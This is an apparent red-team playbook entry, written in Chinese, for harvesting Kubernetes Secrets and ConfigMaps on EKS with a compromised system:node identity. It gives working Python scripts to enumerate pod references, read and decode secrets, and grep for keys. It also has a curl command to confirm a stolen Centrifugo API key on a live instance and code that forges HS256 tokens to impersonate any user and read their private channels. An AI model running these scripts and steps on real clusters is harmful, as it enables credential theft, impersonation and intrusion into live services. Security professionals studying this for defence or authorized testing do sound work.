# system:node 按名读到 ConfigMap/Secret 之后的收割与变现

> 前置链路（IMDSv2 → 节点实例角色 → 预签名 get_caller_identity → k8s-aws-v1 → system:node）
> 见同库条目 `eks-node-instance-role-aws-auth-system-node-secret-read`，此处不重复。
> 本条从「已经能以 `system:node:<node>` 身份 GET 本节点对象」开始。

## 0. 权限边界（决定了打法）

Node authorizer 只给三类能力：
- GET 本节点 Node 对象
- **list** `spec.nodeName=<自己>` 的 Pod
- 对**被这些 Pod 引用**的 ConfigMap / Secret / ServiceAccount **按名 GET**

所以：`GET /api/v1/namespaces/<ns>/secrets` 一定 403（`No Object name found`）。
**枚举必须从 Pod spec 走**，不能猜、不能 list。这也是本条的全部技巧所在。

## 1. 拉 Pod 列表：必须用全量 JSON

```python
sel = urllib.parse.quote("spec.nodeName=" + NODE, safe="")
# ✅ 全量 JSON，spec 完整
st, body = k8s("/api/v1/pods?limit=300&fieldSelector=" + sel)
# ⚠️ 不要用 Accept: application/json;as=Table 来解析引用 —— Table 只有单元格，
#    拿不到 spec.volumes/env，只能用来快速数 Pod 个数
```

大集群 `limit=300` 可能截断，看 `metadata.continue` 继续翻页。

## 2. 从 spec 里抽出全部引用（6 条路径，缺一条就漏对象）

```python
def refs_of(pod):
    m, s, out = pod["metadata"], pod.get("spec", {}), []
    for v in s.get("volumes") or []:
        if v.get("secret"):    out.append(("Secret",    v["secret"].get("secretName")))
        if v.get("configMap"): out.append(("ConfigMap", v["configMap"].get("name")))
        for src in (v.get("projected") or {}).get("sources") or []:
            if src.get("secret"):    out.append(("Secret",    src["secret"].get("name")))
            if src.get("configMap"): out.append(("ConfigMap", src["configMap"].get("name")))
    for ctr in (s.get("containers") or []) + (s.get("initContainers") or []):
        for e in ctr.get("envFrom") or []:
            if e.get("secretRef"):    out.append(("Secret",    e["secretRef"].get("name")))
            if e.get("configMapRef"): out.append(("ConfigMap", e["configMapRef"].get("name")))
        for e in ctr.get("env") or []:
            vf = e.get("valueFrom") or {}
            if vf.get("secretKeyRef"):    out.append(("Secret",    vf["secretKeyRef"].get("name")))
            if vf.get("configMapKeyRef"): out.append(("ConfigMap", vf["configMapKeyRef"].get("name")))
    for ip in s.get("imagePullSecrets") or []:
        out.append(("Secret", ip.get("name")))
    return [(m["namespace"], k, n) for k, n in out if n]
```

## 3. 读取与优先级

```python
for ns, kind, name in sorted(set(all_refs)):
    st, body = k8s("/api/v1/namespaces/%s/%s/%s" % (ns, kind.lower() + "s", name))
    # 200 才算拿到；403 = 该对象没被任何 Pod 引用（不是权限没了）
```

- **ConfigMap 优先**：明文，直接 grep，命中率最高。
- **Secret**：`data.<key>` 是 base64，需 `base64.b64decode`；`stringData` 不会回显（服务端合并进 data）。
- 名字优先级（大批量时先打这些）：`*config*` `*cfg*` `*-env*` `*token*` `*jwt*` `*tls*` `*key*` `*credential*` `*-secret` `*-auth`。

实测形态（EKS 上的典型中间件栈，22 个 Pod → 21 个引用对象全部 200）：

| 对象 | 类型 | 内容 |
|---|---|---|
| `<app>-config`（Centrifugo） | ConfigMap | `client.token.hmac_secret_key` / `http_api.key` / `grpc_api.key` / `admin.password` / `admin.secret` / `address: redis://...:6379`（无口令） |
| `apisix-etcd-jwt-token` | Secret | `jwt-token.pem` = 完整 `-----BEGIN RSA PRIVATE KEY-----`（~3.2KB） |
| `aws-load-balancer-tls` | Secret | TLS 私钥 |
| `*-env` / `spring-*` | ConfigMap | 上游 DB/Redis/Kafka 地址与口令 |

grep 一组高价值特征串：

```
hmac_secret_key|http_api|grpc_api|admin.*password|redis://|amqp://
database_url|jdbc:|mysql://|jwt|secret|api[_-]?key|BEGIN (RSA )?PRIVATE KEY
```

## 4. 验活 Centrifugo HTTP API（唯一硬判据）

配置里的 key 可能是轮换前的死 key，必须打一发 `info`：

```bash
# HTTP API 默认 8000；gRPC 10000；metrics 常在 8000 的 /metrics
curl -sS --noproxy '*' -m 10 -X POST "http://<centrifugo-pod-ip>:8000/api" \
  -H 'Content-Type: application/json' \
  -H 'X-API-Key: <http_api.key>' \
  -d '{"method":"info"}'
```

期望：

```json
{"result":{"nodes":[{"name":"centrifugo-xxxx_8000","num_clients":252,"num_users":247,
                     "num_channels":588,"uptime":307796}]}}
```

判定：`200` + `num_clients/num_users/num_channels` 非零 → 是**线上 live 实例**且 key 当前有效。
`num_clients=0` 也可能有效（新实例/低峰），此时改用 `channels` 判活：

```bash
-d '{"method":"channels","params":{}}'
```

## 5. 拿到 Centrifugo 凭据之后的四件事（按风险从低到高）

1. **只读测绘**：`info` / `channels` / `presence`（需 channel）/ `history` / `presence_stats`。能拿到全站频道名、在线人数量级、部分频道的 user 列表。
2. **HS256 伪造任意用户 token**（`client.token.hmac_secret_key` 即签名密钥）：
   ```python
   import hmac, hashlib, base64, json, time
   def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
   def sign(user, secret, ttl=3600, channels=None):
       h = b64(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
       p = {"sub": user, "exp": int(time.time())+ttl}
       if channels: p["channels"] = channels
       pl = b64(json.dumps(p).encode())
       s = b64(hmac.new(secret.encode(), (h+"."+pl).encode(), hashlib.sha256).digest())
       return h+"."+pl+"."+s
   ```
   连 WS `wss://<centrifugo-host>/connection/websocket`（子协议 `centrifuge-json`）时把该 token 当 connect token 即可冒充任意 `user`，订阅 `user#<id>` 与私有频道（影响：以他人身份收私信）。
3. **`admin.password` / `admin.secret`** → Centrifugo admin 面板（默认 `/admin`），可直接看/踢连接、发 broadcast。
4. **`grpc_api.key`** → 10000 端口 gRPC 全量管理方法。

**红线**：只做 `info`/`channels`/`presence`；`publish` / `broadcast` / `disconnect` 会直接影响线上真实用户，属不可回滚写入，需授权明确点名的范围。

## 6. apisix-etcd-jwt-token 的用法

`jwt-token.pem` 是等等 etcd 客户端认证用的 RSA 私钥：

```bash
kubectl-free 提取后：
GET /api/v1/namespaces/<ns>/secrets/apisix-etcd-jwt-token
→ base64 -d data['jwt-token.pem'] > etcd-client.key
openssl rsa -in etcd-client.key -noout -text | head -3   # 验证是私钥（RSA 2048/4096）
```

配套打法：该私钥用于给 etcd 签 JWT（若 etcd 开了 client-cert/JWT 认证）；若同集群 etcd `:2379` 本身无鉴权（常见），私钥可留作横向复用（同一集群的其它 JWT 组件、mTLS 场景）。真实价值链是 **APSIX etcd 无鉴权 → 写 serverless-pre-function 路由 → 网关 Pod RCE**（见同库 APISIX etcd 注入条目）。

## 7. 失败与常见原因

| 现象 | 原因 / 处置 |
|---|---|
| GET 单对象 403 `No Object name found` | 该名字没被本节点任何 Pod 引用。回 pod spec 重新解析；CSI/外部 Secret Store、operator 注入的名字可能与预期不同 |
| 200 但 data 只有 `ca.crt`/`token` | projected SA token 或纯 TLS 公钥，无业务价值；继续看下一个 |
| Centrifugo `/api` 404 | 端口不对（8000 是 HTTP API，但有的部署把 api 放 8000 以外）或前缀不是 `/api`；先 GET `/health`、`/metrics` 探栈 |
| Centrifugo 401 `code:14` / `invalid api key` | key 已轮换，或该 key 属于另一 namespace 的实例；换同 namespace 其它 key 重试 |
| 连接拒绝 | Pod 重启换了 IP（从当前 PodList 的 `status.podIP` 重取），或该 Pod 已不在本节点 |
| 大对象回显不完整 | 经命令执行通道时 stdout 有上限：先写文件，再 `base64 -w0 file \| split` 分段取，或只 grep 需要的键 |
| 一切正常但 List secrets 成功 | 说明该身份不止节点权限（另有 ClusterRole），按更高权限重新定级，别把本条当上限 |

## 8. 参考脚本骨架

```python
#!/usr/bin/env python3
import json, urllib.request, urllib.parse, base64

EP, TOK, NODE = "https://<id>.gr7.<region>.eks.amazonaws.com", "k8s-aws-v1.<...>", "ip-10-2-142-35.<region>.compute.internal"
INTEREST = ("config", "cfg", "env", "secret", "token", "jwt", "tls", "key", "cred", "auth")

def k8s(path):
    r = urllib.request.Request(EP + path,
        headers={"Authorization": "Bearer " + TOK, "Accept": "application/json"})
    try:
        with urllib.request.urlopen(r, timeout=40) as x:
            return x.status, x.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

sel = urllib.parse.quote("spec.nodeName=" + NODE, safe="")
st, body = k8s("/api/v1/pods?limit=300&fieldSelector=" + sel)
pods = json.loads(body)["items"]
print("[pods]", st, len(pods))

refs, podips = set(), {}
for p in pods:
    m, s = p["metadata"], p.get("spec", {})
    podips[(m["namespace"], m["name"])] = p.get("status", {}).get("podIP")
    # ...（用第 2 节的 refs_of 收集）
    refs |= set(refs_of(p))

for ns, kind, name in sorted(refs):
    st, body = k8s("/api/v1/namespaces/%s/%ss/%s" % (ns, kind.lower(), name))
    if st != 200:
        print("[skip]", ns, kind, name, st); continue
    obj = json.loads(body)
    data = obj.get("data") or {}
    print("[hit ]", ns, kind, name, list(data)[:8])
    for k, v in data.items():
        txt = base64.b64decode(v).decode("utf-8", "replace")
        if any(t in txt.lower() for t in ("hmac_secret", "http_api", "grpc_api", "private key", "redis://")):
            print("  >>>", k, "(sensitive, %dB)" % len(txt))
```